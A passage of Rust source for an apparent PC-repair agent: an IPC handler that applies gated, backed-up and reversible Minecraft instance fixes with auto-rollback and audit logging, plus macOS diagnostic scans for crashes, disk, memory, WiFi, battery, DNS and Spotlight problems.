    return JsonRpcResponse::error(id, INVALID_PARAMS, msg);
  }

  let Some(home) = dirs::home_dir() else {
    return JsonRpcResponse::error(id, INTERNAL_ERROR, "could not resolve home directory");
  };
  let base_dir = home.join(".justfixit");

  // Kill-switch check. Consent was already validated and consumed above; pass
  // an explicit verified token gate into ExecutionGates.
  let gates = crate::agent::executor::ExecutionGates::new(
    Some(crate::safety::kill_switch::KillSwitch::new(&base_dir)),
    crate::agent::executor::ConsentGate::token(consent_token.clone(), consent_token),
  )
  .with_backup_scope(backup_scope);

  if let Err(e) = gates.check() {
    warn!(error = %e, "minecraft_apply_fix refused by kill-switch gate");
    return JsonRpcResponse::error(id, INVALID_PARAMS, e.to_string());
  }
  debug!("minecraft_apply_fix: safety gates passed (kill switch + server-side consent)");

  // ── Resolve target Minecraft instance ────────────────────────────────
  let explicit_path = params
    .and_then(|p| p.get("instance_path"))
    .and_then(|v| v.as_str())
    .map(String::from);

  let instance_path: String = if let Some(p) = explicit_path {
    match validate_minecraft_instance_path(&p) {
      Ok(validated) => validated,
      Err(reason) => return JsonRpcResponse::error(id, INVALID_PARAMS, reason),
    }
  } else {
    match first_java_instance_path().await {
      Some(path) => path,
      None => {
        return JsonRpcResponse::error(
          id,
          INVALID_PARAMS,
          "no Minecraft instance found and none provided; pass instance_path",
        );
      }
    }
  };

  let dry_run = params
    .and_then(|p| p.get("dry_run"))
    .and_then(|v| v.as_bool())
    .unwrap_or(false);

  let skip_deps = params
    .and_then(|p| p.get("skip_deps"))
    .and_then(|v| v.as_bool())
    .unwrap_or(false);

  let requested_problem_id = match params.and_then(|p| p.get("problem_id")) {
    None | Some(serde_json::Value::Null) => None,
    Some(v) => match v.as_str().map(str::trim) {
      Some(s) if !s.is_empty() => Some(s.to_string()),
      _ => {
        return JsonRpcResponse::error(
          id,
          INVALID_PARAMS,
          "problem_id must be a non-empty string when provided",
        );
      }
    },
  };

  info!(
    instance_path = %instance_path,
    dry_run,
    skip_deps,
    problem_id = ?requested_problem_id,
    "minecraft_apply_fix starting"
  );

  // ── Diagnose (synchronous; runs in a blocking task because mod scanning
  //    walks the filesystem) ─────────────────────────────────────────────
  let diag_path = instance_path.clone();
  let diagnose_result = tokio::task::spawn_blocking(move || {
    use justfixit_minecraft_core::orchestrator::MinecraftDiagnostics;
    let fs = NativeFileSystem;
    let ar = NativeArchiveReader;
    let system_ram = total_memory_bytes();
    let report = MinecraftDiagnostics::diagnose(&diag_path, system_ram, &fs, &ar);
    (report, system_ram)
  })
  .await;

  let (report, system_ram) = match diagnose_result {
    Ok(t) => t,
    Err(e) => {
      return JsonRpcResponse::error(
        id,
        INTERNAL_ERROR,
        format!("minecraft diagnostic task failed: {e}"),
      );
    }
  };

  let report = match scope_minecraft_report_to_problem_id(report, requested_problem_id.as_deref()) {
    Ok(scoped) => scoped,
    Err(msg) => {
      warn!(instance_path = %instance_path, error = %msg, "minecraft_apply_fix rejected problem_id");
      return JsonRpcResponse::error(id, INVALID_PARAMS, msg);
    }
  };

  if report.issues.is_empty() {
    info!(instance_path = %instance_path, "minecraft_apply_fix: no issues to fix");
    return JsonRpcResponse::success(
      id,
      serde_json::json!({
          "status": "no_issues",
          "instance_path": instance_path,
          "issues_found": 0,
      }),
    );
  }

  let issues_found = report.issues.len();
  let effective_skip_deps =
    effective_minecraft_skip_deps(skip_deps, requested_problem_id.as_deref(), &report);
  info!(
    instance_path = %instance_path,
    issues_found,
    effective_skip_deps,
    "minecraft_apply_fix: issues detected"
  );

  let started_at = Instant::now();
  let MinecraftRepairRun {
    outcome,
    undo_handle,
    system_snapshot: snapshot_id_str,
    backup_dir,
    rolled_back,
  } = match run_minecraft_repair_with_scope(
    &instance_path,
    &report,
    system_ram,
    issues_found,
    dry_run,
    effective_skip_deps,
    backup_scope,
  )
  .await
  {
    Ok(run) => run,
    Err(message) => {
      if !dry_run {
        let reporter =
          crate::agent::outcome_reporter::OutcomeReporter::from_runtime_env(Some(&base_dir));
        let _ = report_ipc_outcome_with_reporter(
          &reporter,
          &crate::ExecutionStatus::Failed,
          false,
          started_at.elapsed().as_millis() as u64,
          0.0,
          requested_problem_id
            .as_deref()
            .unwrap_or("minecraft_repair"),
          "minecraft_native",
        )
        .await;
      }
      return JsonRpcResponse::error(id, INTERNAL_ERROR, message);
    }
  };
  let all_succeeded = outcome.all_succeeded();

  if !dry_run {
    let reporter =
      crate::agent::outcome_reporter::OutcomeReporter::from_runtime_env(Some(&base_dir));
    let status = if rolled_back {
      crate::ExecutionStatus::RolledBack
    } else if all_succeeded {
      crate::ExecutionStatus::Success
    } else {
      crate::ExecutionStatus::Failed
    };
    let _ = report_ipc_outcome_with_reporter(
      &reporter,
      &status,
      rolled_back,
      started_at.elapsed().as_millis() as u64,
      0.0,
      requested_problem_id
        .as_deref()
        .unwrap_or("minecraft_repair"),
      "minecraft_native",
    )
    .await;
  }

  let outcome_json = serde_json::to_value(&outcome).unwrap_or(serde_json::Value::Null);

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "status": if all_succeeded { "success" } else if rolled_back { "rolled_back" } else if outcome.fixed_nothing() { "nothing_fixed" } else { "partial_failure" },
        "instance_path": instance_path,
        "issues_found": issues_found,
        "outcome": outcome_json,
        // Undo handle and changed paths for rollback_fix (see "Manual Undo record" above).
        "snapshot_name": undo_handle,
        "changed_paths": outcome.changed_paths,
        "system_snapshot": snapshot_id_str,
        "backup_dir": backup_dir,
        "backup_scope": backup_scope,
        "rolled_back": rolled_back,
    }),
  )
}

/// What one run of the built-in Minecraft repair did.
struct MinecraftRepairRun {
  outcome: justfixit_minecraft_native::repair::RepairOutcome,
  /// Handle for `rollback_fix` (system snapshot id, else `jfx-backup-<session>`).
  undo_handle: Option<String>,
  system_snapshot: Option<String>,
  backup_dir: Option<String>,
  rolled_back: bool,
}

/// Run the built-in Minecraft repair on `instance_path` for an already-made
/// `report`: instance backup (the rollback net — refused if it can't be
/// taken), optional platform snapshot, apply, auto-rollback on failure,
/// manual-Undo registration and the outcome record. Callers have already
/// passed the consent and kill-switch gates. Shared by `minecraft_apply_fix`
/// (Minecraft page) and the problem-card Fix It path ([`FixPlan::Minecraft`]).
async fn run_minecraft_repair_with_scope(
  instance_path: &str,
  report: &justfixit_minecraft_core::DiagnosticReport,
  system_ram: u64,
  issues_found: usize,
  dry_run: bool,
  skip_deps: bool,
  backup_scope: crate::agent::snapshot::BackupScope,
) -> Result<MinecraftRepairRun, String> {
  use justfixit_minecraft_native::NativeFileSystem;

  // ── Pre-flight snapshot ──────────────────────────────────────────────
  // In non-dry-run mode, failure ABORTS the fix (T-29-15). We must not write
  // files without a rollback net — unless the caller explicitly selected
  // `SkipMalwareSafe`.
  //
  // A Minecraft fix is scoped to one instance directory, so `TargetedFiles`
  // backs up ONLY that instance directory (no full-volume OS snapshot).
  // `FullMachine` additionally takes a platform snapshot when supported.
  let backup = if dry_run || backup_scope == crate::agent::snapshot::BackupScope::SkipMalwareSafe {
    None
  } else {
    let path = instance_path.to_string();
    let built = tokio::task::spawn_blocking(move || {
      let fs = NativeFileSystem;
      let mut b = justfixit_minecraft_core::file_backup::FileBackup::new(&path, &fs)?;
      b.backup_tree(&path, &fs, MINECRAFT_BACKUP_MAX_BYTES)?;
      Ok::<_, String>(b)
    })
    .await;

    match built {
      Ok(Ok(b)) => {
        info!(
          backup_dir = %b.backup_dir(),
          files = b.backed_up_files().len(),
          "pre-flight instance backup created"
        );
        Some(b)
      }
      Ok(Err(e)) => {
        warn!(error = %e, "pre-flight instance backup failed; aborting Minecraft fix for safety");
        return Err(format!(
          "could not back up the Minecraft instance, so the fix was not run — \
           there would have been no way to undo it. Use dry_run=true to preview \
           the fix instead. Details: {e}"
        ));
      }
      Err(e) => {
        return Err(format!("instance backup task failed: {e}"));
      }
    }
  };

  let snapshot_handle = if dry_run
    || backup_scope != crate::agent::snapshot::BackupScope::FullMachine
  {
    None
  } else if crate::fix::file_undo::system_snapshots_disabled() {
    // Test switch (fix/file_undo.rs): the instance backup above is the net.
    warn!(
      "{} is set: skipping the system snapshot; undo will use the instance backup",
      crate::fix::file_undo::DISABLE_SYSTEM_SNAPSHOT_ENV
    );
    None
  } else {
    match crate::agent::snapshot::create_snapshot(&format!("minecraft_apply_fix: {instance_path}"))
      .await
    {
      Ok(h) => {
        info!(snapshot_id = %h.info.platform_id, "pre-flight snapshot created");
        Some(h)
      }
      Err(e) => {
        // No longer fatal — the instance backup above is the net.
        info!(
          error = %e,
          "platform snapshot unavailable; proceeding on the instance backup alone"
        );
        None
      }
    }
  };

  // ── Apply fixes ──────────────────────────────────────────────────────
  // Newer signed copies of the selected packages from the synced catalog
  // replace the embedded ones (re-verified inside apply; see
  // repair::apply_fixes_with_overrides).
  let overrides = tokio::task::spawn_blocking(|| {
    dirs::home_dir()
      .map(|h| load_catalog_package_overrides(&h.join(".justfixit").join("cache")))
      .unwrap_or_default()
  })
  .await
  .unwrap_or_default();
  let outcome = justfixit_minecraft_native::repair::apply_fixes_with_overrides(
    report,
    instance_path,
    system_ram,
    dry_run,
    skip_deps,
    &overrides,
  )
  .await;

  // ── Outcome handling + auto-rollback on failure ──────────────────────
  let all_succeeded = outcome.all_succeeded();
  let snapshot_id_str = snapshot_handle.as_ref().map(|h| h.info.platform_id.clone());

  // Auto-rollback (T-29-15): when fixes fail and a snapshot exists, restore
  // the instance to its pre-fix state. This matches execute_package_gated's
  // semantics. changed_paths is the instance root (full-instance restore).
  // Only a package that failed after it began changing the instance warrants
  // the full-instance restore (ADR 0001 §4a). A fix that failed its
  // pre-flight, signature or validation checks changed nothing, so rolling
  // back would only undo the independent fixes that did apply (QA 0.1.3: the
  // JVM tuner and loader-mismatch fixes were lost to an unrelated missing-
  // dependency pre-flight error).
  let mut rolled_back = false;
  if outcome.rollback_required {
    // Prefer the platform snapshot where one exists — it captures state the
    // instance copy cannot. Fall back to the scoped backup, which is the only
    // net present on a non-elevated Windows machine.
    if let Some(ref handle) = snapshot_handle {
      info!(
        snapshot_id = %handle.info.platform_id,
        packages_failed = outcome.packages_failed,
        "minecraft fix failures detected; auto-rolling back to pre-flight snapshot"
      );
      match crate::agent::snapshot::rollback(handle, &outcome.changed_paths).await {
        Ok(()) => {
          rolled_back = true;
          info!(snapshot_id = %handle.info.platform_id, "auto-rollback complete");
        }
        Err(e) => {
          error!(
            error = %e,
            snapshot_id = %handle.info.platform_id,
            "snapshot auto-rollback failed; falling back to the instance backup"
          );
        }
      }
    }

    if !rolled_back {
      if let Some(ref b) = backup {
        // Same restore-and-clean as manual Undo (fix/file_undo.rs): put the
        // tree back as it was, removing what the fix added, and keep the
        // `.justfixit-backups` session as restore history.
        let restored = tokio::task::block_in_place(|| crate::fix::file_undo::restore_and_clean(b))
          .map(|r| {
            (
              r.files_restored,
              r.artifacts_removed,
              r.cleanup_failures.len(),
            )
          });
        match restored {
          Ok((n, removed, cleanup_failures)) => {
            rolled_back = true;
            info!(
              files_restored = n,
              artifacts_removed = removed,
              cleanup_failures,
              packages_failed = outcome.packages_failed,
              "minecraft fix failures detected; instance restored from pre-flight backup"
            );
          }
          Err(e) => {
            // Leave the backup on disk — it is the user's manual recovery path.
            error!(
              error = %e,
              backup_dir = %b.backup_dir(),
              "instance restore failed; backup left in place for manual recovery"
            );
          }
        }
      }
    }
  } else if let Some(ref handle) = snapshot_handle {
    debug!(snapshot_id = %handle.info.platform_id, "leaving snapshot in place for user recovery window");
  }

  // ── Manual Undo record ───────────────────────────────────────────────
  // Whatever changed stays undoable by `rollback_fix`, with or without a
  // system snapshot: register the instance backup and return the handle as
  // `snapshot_name` (the platform ID when there is one, else jfx-backup-<session>).
  // Before 0.1.3 Undo knew only the snapshot, which a normal macOS user can't
  // mount and non-admin Windows never has (CI QA pipeline 2909545589).
  let mut undo_handle = if rolled_back {
    None
  } else {
    snapshot_id_str.clone()
  };
  if !rolled_back {
    if let (Some(b), Some(home)) = (backup.as_ref(), dirs::home_dir()) {
      let base = home.join(".justfixit");
      match tokio::task::block_in_place(|| {
        crate::fix::file_undo::register(&base, b, snapshot_id_str.as_deref())
      }) {
        Ok(h) => undo_handle = Some(h),
        Err(e) => {
          warn!(error = %e, "could not register the undo record; Undo will need the system snapshot");
        }
      }
    }
  }

  // ── Outcome record (~/.justfixit/audit/outcomes.jsonl) ──────────────
  let record = serde_json::json!({
      "timestamp": chrono::Utc::now().to_rfc3339(),
      "issue_id": format!("minecraft:{instance_path}"),
      "fix_summary": format!("minecraft repair: {} issues, {} packages, {} succeeded, {} failed",
          issues_found, outcome.packages_attempted, outcome.packages_succeeded, outcome.packages_failed),
      "success": all_succeeded,
      "steps_completed": outcome.packages_succeeded,
      "snapshot_name": undo_handle.clone(),
      "system_snapshot": snapshot_id_str.clone(),
      "backup_scope": backup_scope,
      "error": (!all_succeeded).then(|| if outcome.fixed_nothing() {
          "nothing was fixed: no missing dependency could be resolved".to_string()
      } else {
          format!("{} package(s) failed", outcome.packages_failed)
      }),
  });
  append_audit_record("outcomes.jsonl", &record);

  Ok(MinecraftRepairRun {
    outcome,
    undo_handle,
    system_snapshot: snapshot_id_str,
    backup_dir: backup.as_ref().map(|b| b.backup_dir().to_string()),
    rolled_back,
  })
}

// ---------------------------------------------------------------------------
// Mac-specific diagnostic scans
// ---------------------------------------------------------------------------

/// Returns Vec<(problem_json, consent_token)>
#[cfg(target_os = "macos")]
fn run_mac_scans(diag_id: &str) -> Vec<(serde_json::Value, String)> {
  let mut results = Vec::new();

  // Real diagnostics — dig through logs and system state for actual problems
  if let Some(p) = scan_crash_reports(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_kernel_panics(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_memory_pressure(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_disk_errors(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_wifi_disconnects(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_runaway_processes(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_battery_health(diag_id) {
    results.push(p);
  }
  results.extend(scan_log_issues());
  if let Some(p) = scan_dns_resolution(diag_id) {
    results.push(p);
  }
  if let Some(p) = scan_spotlight_stuck(diag_id) {
    results.push(p);
  }

  results
}

#[cfg(not(target_os = "macos"))]
fn run_mac_scans(_diag_id: &str) -> Vec<(serde_json::Value, String)> {
  Vec::new()
}

fn make_problem(
  diag_id: &str,
  prefix: &str,
  title: &str,
  desc: &str,
  severity: &str,
  confidence: f64,
  category: &str,
) -> (serde_json::Value, String) {
  let problem_id = format!("{}-{}", prefix, &diag_id[..8]);
  let token = generate_consent_token();
  // Convert string severity to numeric: 0=critical, 1=warning, 2=info
  let severity_num: u8 = match severity {
    "critical" => 0,
    "warning" => 1,
    "info" => 2,
    _ => 1,
  };
  let problem = serde_json::json!({
      "id": problem_id,
      "title": title,
      "description": desc,
      "severity": severity_num,
      "confidence": confidence,
      "category": category
  });
  (problem, token)
}

fn cmd(program: &str, args: &[&str]) -> Option<String> {
  use std::process::Command;
  let output = Command::new(program).args(args).output().ok()?;
  if output.status.success() {
    Some(String::from_utf8_lossy(&output.stdout).to_string())
  } else {
    Some(String::from_utf8_lossy(&output.stderr).to_string())
  }
}

/// Scan ~/Library/Logs/DiagnosticReports for recent app crashes
#[cfg(target_os = "macos")]
fn scan_crash_reports(diag_id: &str) -> Option<(serde_json::Value, String)> {
  let home = std::env::var("HOME").ok()?;
  let reports_dir = std::path::PathBuf::from(&home).join("Library/Logs/DiagnosticReports");
  if !reports_dir.exists() {
    return None;
  }

  let one_week_ago = std::time::SystemTime::now() - std::time::Duration::from_secs(7 * 86400);
  let mut crash_apps: std::collections::HashMap<String, usize> = std::collections::HashMap::new();
  let mut crash_excerpts: std::collections::HashMap<String, String> =
    std::collections::HashMap::new();

  if let Ok(entries) = std::fs::read_dir(&reports_dir) {
    for entry in entries.flatten() {
      let path = entry.path();
      let name = path
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
      if !name.ends_with(".ips") && !name.ends_with(".crash") {
        continue;
      }
      if let Ok(meta) = entry.metadata() {
        if let Ok(modified) = meta.modified() {
          if modified > one_week_ago {
            let app_name = name
              .split('_')
              .next()
              .or_else(|| name.split('-').next())
              .unwrap_or(&name)
              .to_string();
            *crash_apps.entry(app_name.clone()).or_insert(0) += 1;

            // Read first 30 lines of the most recent crash for this app
            if !crash_excerpts.contains_key(&app_name) {
              if let Ok(content) = std::fs::read_to_string(&path) {
                let excerpt: String = content.lines().take(30).collect::<Vec<_>>().join("\n");
                crash_excerpts.insert(app_name, excerpt);
              }
            }
          }
        }
      }
    }
  }

  let mut repeat_crashers: Vec<_> = crash_apps
    .iter()
    .filter(|(_, count)| **count >= 3)
    .collect();
  repeat_crashers.sort_by(|a, b| b.1.cmp(a.1));

  if repeat_crashers.is_empty() && crash_apps.len() <= 5 {
    return None;
  }

  let mut desc = String::new();
  let mut evidence: Vec<String> = Vec::new();

  if !repeat_crashers.is_empty() {
    desc.push_str("Apps crashing repeatedly in the past week: ");
    for (i, (app, count)) in repeat_crashers.iter().enumerate() {
      if i > 0 {
        desc.push_str(", ");
      }
      desc.push_str(&format!("{app} ({count}x)"));
    }

    // Add actual crash log excerpts as evidence
    for (app, _) in repeat_crashers.iter().take(3) {
      if let Some(excerpt) = crash_excerpts.get(*app) {
        evidence.push(format!("=== Crash report for {} ===", app));
        evidence.push(excerpt.clone());
      }
    }
  } else {
    desc = format!(
      "{} different apps crashed in the past week.",
      crash_apps.len()
    );
  }

  let severity = if repeat_crashers.iter().any(|(_, c)| **c >= 10) {
    "warning"
  } else {
    "info"
  };
  let confidence = if !repeat_crashers.is_empty() {
    0.9
  } else {
    0.7
  };

  let (problem, token) = make_problem(
    diag_id,
    "crash",
    if !repeat_crashers.is_empty() {
      "Apps crashing repeatedly"
    } else {
      "Multiple app crashes detected"
    },
    &desc,
    severity,
    confidence,
    "stability",
  );

  let mut problem_with_evidence = problem;
  if let Some(obj) = problem_with_evidence.as_object_mut() {
    if !evidence.is_empty() {
      obj.insert("evidence".to_string(), serde_json::json!(evidence));
    }
  }

  Some((problem_with_evidence, token))
}

/// Check for kernel panics in /Library/Logs/DiagnosticReports
#[cfg(target_os = "macos")]
fn scan_kernel_panics(diag_id: &str) -> Option<(serde_json::Value, String)> {
  let panic_dir = std::path::PathBuf::from("/Library/Logs/DiagnosticReports");
  if !panic_dir.exists() {
    return None;
  }

  let one_month_ago = std::time::SystemTime::now() - std::time::Duration::from_secs(30 * 86400);
  let mut panic_count = 0;

  if let Ok(entries) = std::fs::read_dir(&panic_dir) {
    for entry in entries.flatten() {
      let name = entry.file_name().to_string_lossy().to_string();
      if !name.contains("panic") && !name.ends_with(".panic") {
        continue;
      }
      if let Ok(meta) = entry.metadata() {
        if let Ok(modified) = meta.modified() {
          if modified > one_month_ago {
            panic_count += 1;
          }
        }
      }
    }
  }

  // Also check shutdown cause for unexpected reboots
  let shutdown_cause = cmd(
    "log",
    &[
      "show",
      "--predicate",
      "eventMessage contains \"Previous shutdown cause\"",
      "--last",
      "7d",
      "--style",
      "compact",
    ],
  );
  let abnormal_shutdowns = shutdown_cause
    .as_ref()
    .map(|s| {
      s.lines()
        .filter(|l| {
          // Cause -1=software, -2=hardware, -3=panic. 5=normal. 3=hard shutdown.
          l.contains("cause: -") || l.contains("cause: 3")
        })
        .count()
    })
    .unwrap_or(0);

  if panic_count > 0 {
    Some(make_problem(
      diag_id,
      "panic",
      "Kernel panics detected",
      &format!(
        "{panic_count} kernel panic(s) in the past month. Your Mac is crashing at the system level — this often indicates a hardware issue or bad driver."
      ),
      "critical",
      0.95,
      "stability",
    ))
  } else if abnormal_shutdowns > 2 {
    Some(make_problem(
      diag_id,
      "shutdown",
      "Unexpected shutdowns detected",
      &format!(
        "{abnormal_shutdowns} abnormal shutdown(s) in the past week. Your Mac may be overheating, losing power, or experiencing hardware issues."
      ),
      "warning",
      0.8,
      "stability",
    ))
  } else {
    None
  }
}

/// Check memory pressure and swap thrashing
#[cfg(target_os = "macos")]
fn scan_memory_pressure(diag_id: &str) -> Option<(serde_json::Value, String)> {
  let swap = cmd("sysctl", &["-n", "vm.swapusage"])?;
  // Parse: "total = 3072.00M  used = 512.00M  free = 2560.00M"
  let used_mb: f64 = swap
    .split("used = ")
    .nth(1)?
    .split('M')
    .next()?
    .trim()
    .parse()
    .ok()?;
  let total_mb: f64 = swap
    .split("total = ")
    .nth(1)?
    .split('M')
    .next()?
    .trim()
    .parse()
    .ok()?;

  if total_mb > 0.0 && used_mb > 0.0 {
    let swap_pct = (used_mb / total_mb) * 100.0;
    if swap_pct > 80.0 && total_mb > 2048.0 {
      return Some(make_problem(
        diag_id,
        "swap",
        "Memory swap thrashing",
        &format!(
          "Your Mac is using {used_mb:.0} MB of swap ({swap_pct:.0}% full). This means RAM is exhausted and your disk is being used as slow memory, causing severe slowdowns."
        ),
        "critical",
        0.95,
        "performance",
      ));
    }
    if swap_pct > 50.0 && total_mb > 4096.0 {
      return Some(make_problem(
        diag_id,
        "swap",
        "High memory pressure",
        &format!(
          "Your Mac is using {used_mb:.0} MB of {total_mb:.0} MB swap space. You may be running too many apps simultaneously."
        ),
        "warning",
        0.85,
        "performance",
      ));
    }
  }
  None
}

/// Check SMART disk status and I/O errors in logs
#[cfg(target_os = "macos")]
fn scan_disk_errors(diag_id: &str) -> Option<(serde_json::Value, String)> {
  // Check SMART status
  let disk_info = cmd("diskutil", &["info", "disk0"])?;
  if disk_info.contains("SMART Status:") {
    if disk_info.contains("Failing") || disk_info.contains("FAILING") {
      return Some(make_problem(
        diag_id,
        "smart",
        "Disk hardware failure detected",
        "Your disk's SMART diagnostics report it is FAILING. Back up your data immediately — this disk may stop working at any time.",
        "critical",
        0.99,
        "hardware",
      ));
    }
  }

  // Check system log for I/O errors
  let io_errors = cmd(
    "log",
    &[
      "show",
      "--predicate",
      "eventMessage contains \"I/O error\" OR eventMessage contains \"disk0s\" AND eventMessage contains \"error\"",
      "--last",
      "24h",
      "--style",
      "compact",
    ],
  );
  let error_count = io_errors
    .as_ref()
    .map(|s| {
      s.lines()
        .filter(|l| l.contains("I/O error") || l.contains("media is not present"))
        .count()
    })
    .unwrap_or(0);

  if error_count > 10 {
    Some(make_problem(
      diag_id,
      "diskio",
      "Disk I/O errors in system log",
      &format!(
        "{error_count} disk I/O errors in the past 24 hours. This could indicate a failing disk, bad cable, or filesystem corruption."
      ),
      "warning",
      0.85,
      "hardware",
    ))
  } else {
    None
  }
}

/// Check WiFi disconnect events in system log
#[cfg(target_os = "macos")]
fn scan_wifi_disconnects(diag_id: &str) -> Option<(serde_json::Value, String)> {
  let wifi_log = cmd(
    "log",
    &[
      "show",
      "--predicate",
      "subsystem == \"com.apple.wifi\" AND (eventMessage contains \"disassociated\" OR eventMessage contains \"deauthenticated\")",
      "--last",
      "24h",
      "--style",
      "compact",
    ],
  )?;
  let disconnect_count = wifi_log
    .lines()
    .filter(|l| !l.trim().is_empty() && !l.starts_with("Filtering"))
    .count();

  if disconnect_count > 20 {
    Some(make_problem(
      diag_id,
      "wifi",
      "WiFi repeatedly disconnecting",
      &format!(
        "Your WiFi disconnected {disconnect_count} times in the past 24 hours. This may be caused by signal interference, router issues, or a WiFi hardware problem."
      ),
      "warning",
      0.85,
      "network",
    ))
  } else if disconnect_count > 5 {
    // Also check signal strength
    let signal = cmd("system_profiler", &["SPAirPortDataType"]);
    let weak_signal = signal
      .as_ref()
      .map(|s| {
        s.lines()
          .find(|l| l.contains("Signal / Noise"))
          .and_then(|l| {
            let sig: i32 = l.split('-').nth(1)?.split(' ').next()?.parse().ok()?;
            Some(sig > 70) // -70dBm or weaker = bad
          })
          .unwrap_or(false)
      })
      .unwrap_or(false);

    if weak_signal {
      Some(make_problem(
        diag_id,
        "wifi",
        "WiFi connection unstable",
        &format!(
          "{disconnect_count} WiFi disconnects in 24h and your signal is weak. Try moving closer to your router or removing obstructions."
        ),
        "info",
        0.8,
        "network",
      ))
    } else {
      None
    }
  } else {
    None
  }
}

/// Find processes consuming excessive CPU for extended periods
#[cfg(target_os = "macos")]
fn scan_runaway_processes(diag_id: &str) -> Option<(serde_json::Value, String)> {
  let ps_output = cmd("ps", &["-eo", "pid,pcpu,etime,comm", "-r"])?;
  let mut runaways = Vec::new();

  for line in ps_output.lines().skip(1) {
    let parts: Vec<&str> = line.split_whitespace().collect();
    if parts.len() < 4 {
      continue;
    }
    let cpu: f64 = parts[1].parse().unwrap_or(0.0);
    let etime = parts[2]; // format: MM:SS or HH:MM:SS or D-HH:MM:SS
    let comm = parts[3..].join(" ");

    if cpu < 90.0 {
      continue;
    } // only care about >90% CPU

    // Parse elapsed time to minutes
    let minutes = if etime.contains('-') {
      // D-HH:MM:SS
      let d: u64 = etime.split('-').next().unwrap_or("0").parse().unwrap_or(0);
      d * 24 * 60 + 60 // at least a day
    } else {
      let parts: Vec<&str> = etime.split(':').collect();
      match parts.len() {
        3 => parts[0].parse::<u64>().unwrap_or(0) * 60 + parts[1].parse::<u64>().unwrap_or(0),
        2 => parts[0].parse::<u64>().unwrap_or(0),
        _ => 0,
      }
    };

    // Skip system processes, only flag if running >10min at high CPU
    let is_system = comm.contains("kernel_task")
      || comm.contains("WindowServer")
      || comm.contains("launchd")
      || comm.contains("mds_stores");
    if !is_system && minutes > 10 {
      runaways.push((comm.clone(), cpu, minutes));
    }
  }

  if !runaways.is_empty() {
    let top = &runaways[0];
    Some(make_problem(
      diag_id,
      "runaway",
      "Runaway process hogging CPU",
      &format!(
        "\"{}\" has been using {:.0}% CPU for {} minutes. This is likely frozen or stuck and may be causing your Mac to run slowly.",
        top.0, top.1, top.2
      ),
      "warning",
      0.9,
      "performance",
    ))
  } else {
    None
  }
}

/// Check battery health on laptops
#[cfg(target_os = "macos")]
fn scan_battery_health(diag_id: &str) -> Option<(serde_json::Value, String)> {
  let power = cmd("system_profiler", &["SPPowerDataType"])?;

  // Check if this is a laptop (has battery info)
  if !power.contains("Cycle Count") {
    return None;
  }

  // Check condition
  if power.contains("Condition: Service Recommended") || power.contains("Condition: Replace") {
    return Some(make_problem(
      diag_id,
      "battery",
      "Battery needs service",
      "macOS reports your battery condition as 'Service Recommended'. Your battery may not hold a charge well and could be swelling.",
      "warning",
      0.95,
      "hardware",
    ));
  }

  // Parse max capacity
  let max_cap = power
    .lines()
    .find(|l| l.contains("Maximum Capacity"))
    .and_then(|l| l.split(':').nth(1))
    .and_then(|v| v.trim().trim_end_matches('%').parse::<u32>().ok());

  if let Some(cap) = max_cap {
    if cap < 80 {
      return Some(make_problem(
        diag_id,
        "battery",
        "Battery degraded",
        &format!(
          "Your battery's maximum capacity is {cap}%. Batteries below 80% hold significantly less charge and may cause unexpected shutdowns."
        ),
        "info",
        0.9,
        "hardware",
      ));
    }
  }

  // Check cycle count (Apple rates most batteries for 1000 cycles)
  let cycles = power
    .lines()
    .find(|l| l.contains("Cycle Count"))
    .and_then(|l| l.split(':').nth(1))
    .and_then(|v| v.trim().parse::<u32>().ok());

  if let Some(c) = cycles {
    if c > 900 {
      return Some(make_problem(
        diag_id,
        "battery",
        "Battery nearing end of life",
        &format!(
          "Your battery has {c} charge cycles (rated for ~1000). It may start degrading soon."
        ),
        "info",
        0.7,
        "hardware",
      ));
    }
  }

  None
}

/// Log problems come from the same classifier as `scan` (signatures, then
/// process health). Raw error counts are never a problem.
#[cfg(target_os = "macos")]
fn scan_log_issues() -> Vec<(serde_json::Value, String)> {
  crate::scanner::checks::log_errors::check()
    .into_iter()
    .filter_map(|issue| serde_json::to_value(issue).ok())
    .map(|problem| (problem, generate_consent_token()))
    .collect()
}

/// Test DNS resolution
#[cfg(target_os = "macos")]
fn scan_dns_resolution(diag_id: &str) -> Option<(serde_json::Value, String)> {
  use std::process::Command;
  let output = Command::new("dig")
    .args(["+short", "+time=3", "+tries=1", "google.com"])
    .output()
    .ok()?;
  let stdout = String::from_utf8_lossy(&output.stdout);
  if stdout.trim().is_empty() || !output.status.success() {
    Some(make_problem(
      diag_id,
      "dns",
      "DNS resolution failing",
      "Your computer can't look up website addresses. Websites won't load even though you may be connected to WiFi.",
      "critical",
      0.9,
      "network",
    ))
  } else {
    None
  }
}

/// Check if Spotlight indexing is stuck
#[cfg(target_os = "macos")]
fn scan_spotlight_stuck(diag_id: &str) -> Option<(serde_json::Value, String)> {
  // Check if mds/mds_stores is consuming excessive CPU
  let ps = cmd("ps", &["-eo", "pcpu,comm"])?;
  let mds_cpu: f64 = ps
    .lines()
    .filter(|l| l.contains("mds_stores") || l.contains("mds "))
    .filter_map(|l| l.split_whitespace().next()?.parse::<f64>().ok())
    .sum();

  if mds_cpu > 80.0 {
    Some(make_problem(
      diag_id,
      "spotlight",
      "Spotlight search indexing stuck",
      &format!(
        "Spotlight is using {mds_cpu:.0}% CPU rebuilding its search index. This slows everything down. It usually finishes on its own, but if it persists we can reset the index."
      ),
      "warning",
      0.8,
      "performance",
    ))
  } else {
    None
  }
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {

  /// Issue #8 at the IPC layer: two fixes that got the same platform snapshot
  /// ID. The second one's unique handle must still make rollback_fix try that
  /// snapshot (not the handle), then fall back to its own file backup.
  #[tokio::test]
  async fn rollback_fix_uses_the_recorded_snapshot_for_a_colliding_snapshot_id() {
    use justfixit_minecraft_core::file_backup::FileBackup;
    use justfixit_minecraft_native::NativeFileSystem;
    let base = tempfile::TempDir::new().unwrap();
    let mk = |n: u8| {
      let tmp = tempfile::TempDir::new().unwrap();
      std::fs::create_dir_all(tmp.path().join("mods")).unwrap();
